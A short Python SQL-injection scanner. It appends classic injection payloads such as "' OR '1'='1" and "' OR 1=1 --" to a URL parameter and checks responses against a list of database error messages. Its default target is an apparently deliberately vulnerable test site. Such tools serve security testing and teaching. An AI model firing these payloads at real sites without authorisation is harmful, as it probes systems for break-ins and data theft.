import requests

# Common SQL injection payloads
payloads = ["'", "' OR '1'='1", "'; --", '" OR "1"="1', "' OR 1=1 --", "' OR '1'='1' /*"]

# Common SQL error signatures
sql_errors = [
    "you have an error in your sql syntax;",
    "warning: mysql",
    "unclosed quotation mark after the character string",
    "quoted string not properly terminated",
    "pg_query(): query failed",
    "mysql_fetch_assoc()",
    "mysql_fetch_array()",
    "mysql_num_rows()",
    "ORA-00933",  # Oracle
    "ORA-00936",
    "ORA-01756",
    "SQL syntax error"
]

def test_sql_injection(url):
    """
    Tests a URL with common SQL injection payloads.

    Args:
        url (str): Target URL with query parameters.

    Returns:
        None. Prints results.
    """
    print(f"[+] Testing SQL injection on: {url}")

    for payload in payloads:
        # Replace parameters with payload one by one
        if "=" not in url:
            print("[!] URL does not contain parameters to test.")
            return

        # Basic implementation: replace parameter value with payload
        injected_url = url.split("=")[0] + "=" + payload
        print(f"[*] Testing payload: {payload}")

        try:
            response = requests.get(injected_url, timeout=5)
            content = response.text.lower()

            # Check for SQL errors in response
            vulnerable = False
            for error in sql_errors:
                if error in content:
                    print(f"[!] Possible SQL Injection vulnerability detected with payload: {payload}")
                    print(f"    Error Signature: {error}")
                    vulnerable = True
                    break

            if not vulnerable:
                print("[-] No SQL error detected with this payload.")

        except requests.exceptions.RequestException as e:
            print(f"[!] Request failed: {e}")

if __name__ == "__main__":
    target_url = "http://testphp.vulnweb.com/listproducts.php?cat=1"
    test_sql_injection(target_url)